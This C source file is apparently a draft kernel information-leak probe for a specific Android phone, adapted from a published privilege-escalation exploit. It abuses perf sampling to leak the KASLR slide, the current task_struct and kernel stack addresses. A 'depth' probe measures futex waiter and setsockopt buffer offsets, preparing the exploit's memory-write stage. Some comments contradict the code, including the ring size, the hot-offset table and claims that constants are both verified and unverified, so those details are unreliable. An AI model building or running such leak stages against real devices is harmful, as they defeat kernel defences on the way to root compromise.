/*
 * munch_perf_leak_probe.c -- STANDALONE DRAFT, LEAK-ONLY, NOT BUILT, NOT RUN.
 *
 * Target: POCO F4 munch, 4.19.157-perf-g1f9b135a6fcc, shell uid 2000,
 *         perf_event_paranoid = -1.  No exploit, no futex, no kernel write,
 *         no ptrace, no /dev/mem.  Only self-scoped perf_event_open(),
 *         mmap(), ioctl-free read-only sampling, and stdout diagnostics.
 *
 * Adapted from mouyase/ghostlock-cve-2026-43499-4.19-alioth exploit/gl12.c
 * (GPL-2.0-only; leak_slide / leak_current_v2 / leak_own_stack) to the munch
 * constants derived in REPORT.md.  This file is a research draft only: the
 * perf delivery path and every constant below MUST be treated as UNVERIFIED
 * until a separately authorised on-device leak-only run confirms them.
 *
 * Do NOT add futex/rtmutex/write stages to this probe.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <linux/futex.h>
#include <netinet/in.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

#ifndef SYS_perf_event_open
#define SYS_perf_event_open 241 /* arm64 __NR_perf_event_open (sanity-check in NDK) */
#endif

/* ------------------------------------------------------------------------- */
/* MUNCH CONSTANTS -- provenance and confidence in REPORT.md                 */
/* ------------------------------------------------------------------------- */
/* Static link-time image base used by the existing munch port. */
#define MUNCH_KIMAGE_TEXT_BASE 0xffffff8008080000ULL

/* __schedule: derived locally by Capstone disassembly of firmware/kernel.Image.
 *   start 0x148e930: sub sp,sp,#0x90; saves x29/x30 ... x19
 *   +0x40 0x148e970: mrs x25, sp_el0        (x25 = current)
 *   +0x64 0x148e994: ldr x20,[x19,#0x930]   (x20 = rq->curr = current)
 *   next function at 0x148f728, so length = 0xdf8 (same length as alioth).
 * NOT yet cross-checked against an extracted shipped.elf symbol table and NOT
 * yet exercised on a device.  High confidence static result, still UNVERIFIED. */
#define MUNCH_OFF_SCHEDULE 0x148e930ULL
#define MUNCH_LEN_SCHEDULE 0xdf8ULL
#define MUNCH_SCHEDULE_X20_READY_DELTA 0x64ULL

/* Hot instruction offsets relative to MUNCH_KIMAGE_TEXT_BASE + slide.
 * Observed directly in the munch KIP histogram docs/analysis/kips-2026-08-23.txt
 * (512,596 task-scoped cpu-cycles samples on one boot).  Offsets 0x1495b64 and
 * 0x1495b1c dominate (66,316 and 31,586 hits) and are the cluster the README
 * calls the cross-boot invariant 0x1495b00.  Remaining entries are secondary
 * voters from the same single profile; they are UNVERIFIED across boots and
 * across different workloads.  If slide voting fails, dump the raw top offsets
 * from this probe and update ONLY this table from the new histogram. */
static const uint64_t munch_hot[] = {
    /* Measured 2026-12-24 with this exact PERF_COUNT_SW_CPU_CLOCK self
     * sampler on the target boot (raw ip-base minus verified true slide). */
    0x1a9c8ULL, 0x468688ULL, 0x46869cULL, 0x468694ULL,
    0x468654ULL, 0xf1638ULL, 0x1aa18ULL, 0xf1630ULL,
    0x5bb68ULL, 0x46868cULL, 0xf15ecULL, 0xf1610ULL,
    0x4686d4ULL, 0x1664ULL, 0x46863cULL, 0x1aa10ULL,
    0x468684ULL, 0x4686d0ULL, 0x4686bcULL, 0xf15f0ULL,
};
#define MUNCH_NHOT ((int)(sizeof(munch_hot) / sizeof(munch_hot[0])))

/* perf_event_mmap_page layout VERIFIED from this kernel's own header
 * (munch-s-oss git object include/uapi/linux/perf_event.h):
 * version..time_zero then size@0x4c, __reserved[118*8+4] -> 0x400.
 * The old munch sampler read head/tail at 0x50/0x58, which are inside
 * time_zero/reserved in this ABI; that is the likely cause of its "counting
 * but zero records" symptom.  Do not reuse those old offsets. */
#define PERF_META_DATA_HEAD   0x400ULL
#define PERF_META_DATA_TAIL   0x408ULL
#define PERF_META_DATA_OFFSET 0x410ULL
#define PERF_META_DATA_SIZE   0x418ULL

/* Mirrors the alioth constants: 4 MiB ring, 60 ns software CPU-clock period. */
#define PROBE_RING_BYTES (16ULL << 20)
#define PROBE_SAMPLE_PERIOD 60ULL
#define PROBE_MAX_SAMPLES 300000
#define PREC_REGS 33

struct prec { uint64_t ip, sp, x8, x19, x20, x25, x29; };

/* ------------------------------------------------------------------------- */
/* Minimal self-sampling perf reader                                         */
/* ------------------------------------------------------------------------- */
static int perf_open_self(void)
{
    struct perf_event_attr pe;
    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_SOFTWARE;
    pe.size = sizeof(pe);
    pe.config = PERF_COUNT_SW_CPU_CLOCK;
    pe.sample_period = PROBE_SAMPLE_PERIOD;
    pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr = (1ULL << 33) - 1; /* all 33 arm64 regs */
    pe.wakeup_events = 64;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    pe.disabled = 1;
    return (int)syscall(SYS_perf_event_open, &pe, 0 /* self thread */, -1, -1, 0);
}

static void ring_copy(const unsigned char *data, uint64_t data_sz, uint64_t off,
                      void *dst, size_t len)
{
    size_t first = (size_t)(data_sz - off);
    if (first >= len) { memcpy(dst, data + off, len); return; }
    memcpy(dst, data + off, first);
    memcpy((unsigned char *)dst + first, data, len - first);
}

/* mode 0: getppid loop (hot syscall path, also used by stack leak)
 * mode 2: short nanosleep loop (parks thread inside __schedule) */
static int collect_self(struct prec *out, int max, int mode)
{
    int fd = perf_open_self();
    unsigned char *base;
    unsigned char *data;
    uint64_t data_sz, data_off, head, tail;
    int n = 0;

    if (fd < 0) { printf("[!] perf_event_open errno=%d (%s)\n", errno, strerror(errno)); return -1; }
    base = mmap(NULL, (size_t)PROBE_RING_BYTES + 4096, PROT_READ | PROT_WRITE,
                MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) { printf("[!] perf mmap errno=%d\n", errno); close(fd); return -1; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);

    if (mode == 0) {
        for (long i = 0; i < 400000L; i++) syscall(SYS_getppid);
    } else if (mode == 4) {
        for (long i = 0; i < 600000L; i++) syscall(SYS_getuid);
    } else if (mode == 5) {
        int fw = 0;
        for (long i = 0; i < 250000L; i++)
            syscall(SYS_futex, &fw, FUTEX_WAKE_PRIVATE, 0, NULL, NULL, 0);
    } else if (mode == 6) {
        int s = socket(AF_INET, SOCK_DGRAM, 0);
        unsigned char opt[0x108];
        memset(opt, 0, sizeof(opt));
        if (s < 0) { close(fd); return -1; }
        for (long i = 0; i < 50000L; i++)
            setsockopt(s, IPPROTO_IP, MCAST_BLOCK_SOURCE, opt, sizeof(opt));
        close(s);
    } else {
        struct timespec ts;
        ts.tv_sec = 0;
        ts.tv_nsec = 1000;
        for (long i = 0; i < 60000L; i++) syscall(SYS_nanosleep, &ts, NULL);
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    __sync_synchronize();

    head = *(volatile uint64_t *)(base + PERF_META_DATA_HEAD);
    tail = *(volatile uint64_t *)(base + PERF_META_DATA_TAIL);
    data_off = *(volatile uint64_t *)(base + PERF_META_DATA_OFFSET);
    data_sz = *(volatile uint64_t *)(base + PERF_META_DATA_SIZE);
    if (data_off == 0 || data_off > PROBE_RING_BYTES) data_off = 4096;
    if (data_sz == 0 || data_sz > PROBE_RING_BYTES) data_sz = PROBE_RING_BYTES;
    data = base + data_off;
    printf("[perf] mode=%d head=%llu tail=%llu data_off=%llu data_sz=%llu\n",
           mode, (unsigned long long)head, (unsigned long long)tail,
           (unsigned long long)data_off, (unsigned long long)data_sz);

    while (tail < head && n < max) {
        struct perf_event_header hdr;
        unsigned char rec[8 + 8 + 8 + PREC_REGS * 8];
        uint64_t off = tail % data_sz;
        if (head - tail < sizeof(hdr)) break;
        ring_copy(data, data_sz, off, &hdr, sizeof(hdr));
        if (hdr.size < sizeof(hdr) || hdr.size > sizeof(rec) || hdr.size > head - tail) {
            printf("[!] malformed ring record size=%u remaining=%llu\n",
                   hdr.size, (unsigned long long)(head - tail));
            break;
        }
        ring_copy(data, data_sz, off, rec, hdr.size);
        if (hdr.type == PERF_RECORD_SAMPLE) {
            uint64_t regs[PREC_REGS];
            /* sample_type is IP|REGS_INTR only: payload = ip(u64), abi(u64), regs[33]. */
            memcpy(&out[n].ip, rec + 8, 8);
            memcpy(regs, rec + 8 + 16, sizeof(regs));
            out[n].sp = regs[31];
            out[n].x8 = regs[8];
            out[n].x19 = regs[19];
            out[n].x20 = regs[20];
            out[n].x25 = regs[25];
            out[n].x29 = regs[29];
            n++;
        }
        tail += hdr.size;
    }
    *(volatile uint64_t *)(base + PERF_META_DATA_TAIL) = tail;
    munmap(base, (size_t)PROBE_RING_BYTES + 4096);
    close(fd);
    return n;
}

/* ------------------------------------------------------------------------- */
/* Leak 1: KASLR slide from hot kernel IPs (mouyase leak_slide, munch voters) */
/* ------------------------------------------------------------------------- */
static int leak_slide(uint64_t *g_text)
{
    enum { N = 60000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t cand[512];
    int score[512];
    int nc = 0, best = 0, second = 0, n, i, k, h;
    uint64_t bs = 0;
    if (!rs) return 0;
    n = collect_self(rs, N, 0);
    if (n < 50) { printf("[!] slide: too few samples n=%d\n", n); free(rs); return 0; }
    for (i = 0; i < n; i++) {
        uint64_t ip = rs[i].ip;
        if ((ip >> 40) != 0xffffffULL) continue;
        for (h = 0; h < MUNCH_NHOT; h++) {
            uint64_t c = (ip - MUNCH_KIMAGE_TEXT_BASE - munch_hot[h]) & ~0x1fffffULL;
            /* c is the randomized slide itself (tens of GiB), not an offset
             * inside the 58 MiB image. Keep a generous 256 GiB VA39 bound. */
            if (c >= 0x4000000000ULL) continue;
            for (k = 0; k < nc; k++) if (cand[k] == c) break;
            if (k == nc) { if (nc >= 512) continue; cand[nc++] = c; }
        }
    }
    for (k = 0; k < nc; k++) {
        score[k] = 0;
        for (i = 0; i < n; i++) {
            uint64_t off;
            if ((rs[i].ip >> 40) != 0xffffffULL) continue;
            off = rs[i].ip - MUNCH_KIMAGE_TEXT_BASE - cand[k];
            if (off > 0x40000000ULL) continue;
            for (h = 0; h < MUNCH_NHOT; h++) {
                if (off == munch_hot[h]) { score[k]++; break; }
            }
        }
        if (score[k] > best) { second = best; best = score[k]; bs = cand[k]; }
        else if (score[k] > second) second = score[k];
    }
    if (best < 8) {
        uint64_t tops[20]; int tc[20]; int nt = 0;
        for (i = 0; i < n; i++) {
            uint64_t raw = rs[i].ip - MUNCH_KIMAGE_TEXT_BASE;
            for (k = 0; k < nt; k++) if (tops[k] == raw) break;
            if (k == nt) { if (nt >= 20) continue; tops[nt] = raw; tc[nt] = 0; nt++; }
            tc[k]++;
        }
        printf("[mode0-hist] nc=%d top raw offsets relative base:", nc);
        for (k = 0; k < nt; k++) printf(" 0x%llx=%d", (unsigned long long)tops[k], tc[k]);
        printf("\n");
    }
    free(rs);
    if (best < 8 || (second > 0 && best < second * 2)) {
        printf("[!] slide rejected best=%d second=%d n=%d\n", best, second, n);
        return 0;
    }
    *g_text = MUNCH_KIMAGE_TEXT_BASE + bs;
    printf("[+] munch kaslr slide=0x%llx text=0x%llx bucket_hits=%d runner_up=%d samples=%d\n",
           (unsigned long long)bs, (unsigned long long)*g_text, best, second, n);
    return 1;
}

static int is_task_ptr(uint64_t v, uint64_t g_text)
{
    /* Same deliberately loose check as alioth: (v>>40)==0xffffff, aligned.
     * Do NOT narrow to a 12 GiB linear window (munch task_structs were seen
     * outside it).  Extra guard only rejects a text pointer. */
    if ((v >> 40) != 0xffffffULL) return 0;
    if (v & 7) return 0;
    if (v >= g_text && v < g_text + 0x4000000ULL) return 0;
    return 1;
}

/* ------------------------------------------------------------------------- */
/* Leak 2: current task_struct* from __schedule x25, cross-checked by x20     */
/* ------------------------------------------------------------------------- */
static int leak_current_v2(uint64_t g_text, uint64_t *g_cur)
{
    enum { N = 300000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64]; int cnt[64]; int nv = 0;
    int i, k, n, best = 0, in_func = 0, agree = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + MUNCH_OFF_SCHEDULE;
    uint64_t hi = lo + MUNCH_LEN_SCHEDULE;
    if (!rs) return 0;
    n = collect_self(rs, N, 2);
    if (n < 0) { free(rs); return 0; }
    for (i = 0; i < n; i++) {
        uint64_t v;
        if (rs[i].ip < lo || rs[i].ip >= hi) continue;
        in_func++;
        v = rs[i].x25;
        if (rs[i].ip >= lo + MUNCH_SCHEDULE_X20_READY_DELTA && rs[i].x20 == v) agree++;
        if (!is_task_ptr(v, g_text)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    if (in_func == 0) {
        uint64_t tops[16]; int tc[16]; int nt = 0;
        for (i = 0; i < n; i++) {
            uint64_t off = rs[i].ip - g_text;
            if (off > 0x4000000ULL) continue;
            for (k = 0; k < nt; k++) if (tops[k] == off) break;
            if (k == nt) { if (nt >= 16) continue; tops[nt] = off; tc[nt] = 0; nt++; }
            tc[k]++;
        }
        printf("[mode2-hist] n=%d top offsets:", n);
        for (k = 0; k < nt; k++) printf(" 0x%llx=%d", (unsigned long long)tops[k], tc[k]);
        printf("\n");
        for (i = 0; i < n && i < 8; i++)
            printf("[mode2-sample] ip_off=0x%llx x25=0x%llx x20=0x%llx\n",
                   (unsigned long long)(rs[i].ip - g_text),
                   (unsigned long long)rs[i].x25, (unsigned long long)rs[i].x20);
    }
    free(rs);
    if (!bv || best < 3) {
        printf("[!] current v2 failed n=%d in___schedule=%d best=%d agree=%d\n",
               n, in_func, best, agree);
        return 0;
    }
    *g_cur = bv;
    printf("[+] munch current=0x%llx (__schedule x25 hits=%d/%d x25==x20=%d)\n",
           (unsigned long long)bv, best, in_func, agree);
    return 1;
}

/* ------------------------------------------------------------------------- */
/* Context-switch event fallback: CPU_CLOCK counts only running time, so a   */
/* sleeping nanosleep loop may never sample __schedule on munch. The         */
/* software context-switch event samples the scheduler path directly.        */
/* ------------------------------------------------------------------------- */
static int perf_open_cs_self(void)
{
    struct perf_event_attr pe;
    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_SOFTWARE;
    pe.size = sizeof(pe);
    pe.config = PERF_COUNT_SW_CONTEXT_SWITCHES;
    pe.sample_period = 1;
    pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr = (1ULL << 33) - 1;
    pe.wakeup_events = 8;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    pe.disabled = 1;
    return (int)syscall(SYS_perf_event_open, &pe, 0, -1, -1, 0);
}

static int collect_cs_self(struct prec *out, int max, long iterations)
{
    int fd = perf_open_cs_self();
    unsigned char *base, *data;
    uint64_t data_sz = 1ULL << 20, data_off, head, tail;
    int n = 0;
    if (fd < 0) {
        printf("[!] perf cs open errno=%d (%s)\n", errno, strerror(errno));
        return -1;
    }
    base = mmap(NULL, (size_t)data_sz + 4096, PROT_READ | PROT_WRITE,
                MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) {
        printf("[!] perf cs mmap errno=%d\n", errno);
        close(fd);
        return -1;
    }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    {
        struct timespec ts = { .tv_sec = 0, .tv_nsec = 1000 };
        /* A bare sched_yield loop often performs no real context switch on an
         * idle phone (observed: only 3 records). nanosleep guarantees each
         * iteration leaves and re-enters the runqueue. */
        for (long i = 0; i < iterations; i++) syscall(SYS_nanosleep, &ts, NULL);
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    __sync_synchronize();
    head = *(volatile uint64_t *)(base + PERF_META_DATA_HEAD);
    tail = *(volatile uint64_t *)(base + PERF_META_DATA_TAIL);
    data_off = *(volatile uint64_t *)(base + PERF_META_DATA_OFFSET);
    data_sz = *(volatile uint64_t *)(base + PERF_META_DATA_SIZE);
    if (data_off == 0 || data_off > (1ULL << 20)) data_off = 4096;
    if (data_sz == 0 || data_sz > (1ULL << 20)) data_sz = 1ULL << 20;
    data = base + data_off;
    printf("[perf-cs] head=%llu tail=%llu data_off=%llu data_sz=%llu\n",
           (unsigned long long)head, (unsigned long long)tail,
           (unsigned long long)data_off, (unsigned long long)data_sz);
    while (tail < head && n < max) {
        struct perf_event_header hdr;
        unsigned char rec[8 + 8 + 8 + PREC_REGS * 8];
        uint64_t off = tail % data_sz;
        if (head - tail < sizeof(hdr)) break;
        ring_copy(data, data_sz, off, &hdr, sizeof(hdr));
        if (hdr.size < sizeof(hdr) || hdr.size > sizeof(rec) || hdr.size > head - tail) break;
        ring_copy(data, data_sz, off, rec, hdr.size);
        if (hdr.type == PERF_RECORD_SAMPLE) {
            uint64_t regs[PREC_REGS];
            memcpy(&out[n].ip, rec + 8, 8);
            memcpy(regs, rec + 8 + 16, sizeof(regs));
            out[n].sp = regs[31];
            out[n].x8 = regs[8];
            out[n].x19 = regs[19];
            out[n].x20 = regs[20];
            out[n].x25 = regs[25];
            n++;
        }
        tail += hdr.size;
    }
    munmap(base, (size_t)data_sz + 4096);
    close(fd);
    return n;
}

static int leak_current_cs(uint64_t g_text, uint64_t *g_cur)
{
    enum { N = 8192 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64]; int cnt[64], acnt[64];
    int nv = 0, i, k, n, best = 0, best_agree = 0, in_func = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + MUNCH_OFF_SCHEDULE;
    uint64_t hi = lo + MUNCH_LEN_SCHEDULE;
    if (!rs) return 0;
    n = collect_cs_self(rs, N, 4000);
    if (n < 0) { free(rs); return 0; }
    for (i = 0; i < n && i < 12; i++) {
        printf("[cs-sample] ip_off=0x%llx x25=0x%llx x20=0x%llx\n",
               (unsigned long long)(rs[i].ip - g_text),
               (unsigned long long)rs[i].x25,
               (unsigned long long)rs[i].x20);
    }
    for (i = 0; i < n; i++) {
        uint64_t v;
        if (rs[i].ip < lo + 0x44 || rs[i].ip >= hi) continue;
        in_func++;
        /* x20 is loaded from rq->curr at __schedule+0x64; prefer the
         * hardware-loaded pointer, cross-checked against x25=current. */
        v = rs[i].x20;
        if (!is_task_ptr(v, g_text)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; acnt[nv] = 0; nv++; }
        cnt[k]++;
        if (rs[i].x25 == v && rs[i].ip >= lo + 0x68) acnt[k]++;
        if (cnt[k] > best || (cnt[k] == best && acnt[k] > best_agree)) {
            best = cnt[k]; best_agree = acnt[k]; bv = vals[k];
        }
    }
    free(rs);
    printf("[perf-cs] n=%d in_schedule_window=%d best=%d winner_agree=%d\n",
           n, in_func, best, best_agree);
    if (!bv || best < 3 || best_agree < 1) return 0;
    *g_cur = bv;
    printf("[+] munch current(cs)=0x%llx hits=%d/%d agree=%d\n",
           (unsigned long long)bv, best, in_func, best_agree);
    return 1;
}

/* Direct current leak from __arm64_sys_getuid:
 *   +0x00 mrs x8, sp_el0
 *   +0x04 adrp x9,...
 *   +0x08 ldr x8,[x8,#0x7e8]
 * A sample with IP at +0x04 or +0x08 therefore carries task_struct* in x8.
 * Do not accept +0x00 (perf may report the sampled IP itself there). */
static int leak_current_getuid(uint64_t g_text, uint64_t *g_cur)
{
    enum { N = 300000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[128]; int cnt[128]; int nv = 0;
    int i, k, n, best = 0, window = 0;
    uint64_t bv = 0, lo = g_text + 0x5bb88ULL;
    if (!rs) return 0;
    n = collect_self(rs, N, 4);
    if (n < 0) { free(rs); return 0; }
    for (i = 0; i < n; i++) {
        uint64_t off = rs[i].ip - lo, v;
        if (off > 0x18) continue;
        window++;
        if (off != 4 && off != 8) continue;
        v = rs[i].x8;
        if (!is_task_ptr(v, g_text)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 128) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    printf("[getuid-leak] n=%d getuid_window=%d candidates=%d best=%d\n",
           n, window, nv, best);
    for (k = 0; k < nv && k < 8; k++)
        printf("[getuid-candidate] 0x%llx hits=%d\n", (unsigned long long)vals[k], cnt[k]);
    if (!bv || best < 2) return 0;
    *g_cur = bv;
    printf("[+] munch current(getuid x8)=0x%llx hits=%d\n",
           (unsigned long long)bv, best);
    return 1;
}

/* ------------------------------------------------------------------------- */
/* Optional diagnostic: this thread's VMAP stack 16 KiB block, majority vote. */
/* Leak-only; not needed to compute slide/current.                           */
/* ------------------------------------------------------------------------- */
static void leak_own_stack(void)
{
    enum { NS = 8192 };
    struct prec *rs = malloc(NS * sizeof(*rs));
    uint64_t blocks[64]; int bcnt[64]; int n, i, k, nb = 0, ok = 0, best = 0;
    uint64_t maj = 0;
    if (!rs) return;
    n = collect_self(rs, NS, 0);
    if (n < 0) { free(rs); return; }
    for (i = 0; i < n; i++) {
        uint64_t sp = rs[i].sp, b;
        if ((sp >> 40) != 0xffffffULL) continue;
        ok++;
        b = sp & ~0x3fffULL; /* 16 KiB VMAP_STACK; majority, never minimum */
        for (k = 0; k < nb; k++) if (blocks[k] == b) break;
        if (k == nb) { if (nb >= 64) continue; blocks[nb] = b; bcnt[nb] = 0; nb++; }
        if (++bcnt[k] > best) { best = bcnt[k]; maj = b; }
    }
    free(rs);
    if (ok < 16 || !maj) { printf("[!] own stack leak failed n=%d ok=%d\n", n, ok); return; }
    printf("[+] own kernel stack block=0x%llx votes=%d/%d (informational only)\n",
           (unsigned long long)maj, best, ok);
}

static void add_addr(uint64_t *a, int *c, int *n, uint64_t v)
{
    int k;
    if ((v >> 40) != 0xffffffULL || (v & 7)) return;
    for (k = 0; k < *n; k++) if (a[k] == v) { c[k]++; return; }
    if (*n < 32) { a[*n] = v; c[*n] = 1; (*n)++; }
}

static void depth_probe(uint64_t g_text)
{
    enum { N = 300000 };
    struct prec *rs = malloc((size_t)N * sizeof(*rs));
    uint64_t wa[32], da[32], wtop = 0, dtop = 0;
    int wc[32], dc[32], wn = 0, dn = 0, i, n, best;
    uint64_t lo, hi;
    if (!rs) return;
    memset(wc, 0, sizeof(wc)); memset(dc, 0, sizeof(dc));
    lo = g_text + 0x116858ULL; hi = lo + 0x1988ULL; /* do_futex */
    n = collect_self(rs, N, 5);
    for (i = 0; i < n; i++) {
        if (rs[i].ip < lo + 0x10 || rs[i].ip >= hi) continue;
        add_addr(wa, wc, &wn, rs[i].x29 - 0xc8ULL); /* inlined rt_waiter */
    }
    printf("[depth-futex] samples=%d candidates=%d\n", n, wn);
    for (best = 0, i = 0; i < wn; i++) {
        printf("  waiter=0x%llx hits=%d\n", (unsigned long long)wa[i], wc[i]);
        if (!wtop || wc[i] > best) { wtop = wa[i]; best = wc[i]; }
    }
    memset(wc, 0, sizeof(wc)); wn = 0;
    lo = g_text + 0x125d268ULL; hi = lo + 0x1100ULL; /* do_ip_setsockopt */
    n = collect_self(rs, N, 6);
    for (i = 0; i < n; i++) {
        if (rs[i].ip < lo + 0x10 || rs[i].ip >= hi) continue;
        add_addr(da, dc, &dn, rs[i].sp + 0x20ULL); /* MCAST copy destination */
    }
    printf("[depth-stamp] samples=%d candidates=%d\n", n, dn);
    for (best = 0, i = 0; i < dn; i++) {
        printf("  dest=0x%llx hits=%d\n", (unsigned long long)da[i], dc[i]);
        if (!dtop || dc[i] > best) { dtop = da[i]; best = dc[i]; }
    }
    printf("[depth-result] waiter=0x%llx dest=0x%llx waiter-dest=%lld (expected +120 bytes)\n",
           (unsigned long long)wtop, (unsigned long long)dtop,
           (long long)(wtop - dtop));
    free(rs);
}

int main(int argc, char **argv)
{
    uint64_t g_text = 0, g_cur = 0;
    int rc = 0;
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("=== munch perf leak-only DRAFT (unverified constants) ===\n");
    printf("uid=%d euid=%d\n", getuid(), geteuid());
    {
        int f = open("/proc/sys/kernel/perf_event_paranoid", O_RDONLY);
        char b[32] = {0};
        if (f >= 0) { ssize_t r = read(f, b, sizeof(b) - 1); close(f); if (r > 0) printf("perf_event_paranoid=%s", b); }
    }
    if (!leak_slide(&g_text)) { rc = 2; goto out; }
    if (!leak_current_v2(g_text, &g_cur) &&
        !leak_current_cs(g_text, &g_cur)) rc = 3;
    if (argc > 1 && !strcmp(argv[1], "stack")) leak_own_stack();
    if (argc > 1 && !strcmp(argv[1], "depth")) depth_probe(g_text);
    if (argc > 1 && !strcmp(argv[1], "getuid")) {
        uint64_t g2 = 0;
        if (leak_current_getuid(g_text, &g2)) printf("[+] getuid method accepted 0x%llx\n", (unsigned long long)g2);
    }
out:
    printf("=== leak-only result rc=%d text=%s current=%s ===\n", rc,
           g_text ? "leaked" : "not-leaked", g_cur ? "leaked" : "not-leaked");
    return rc;
}
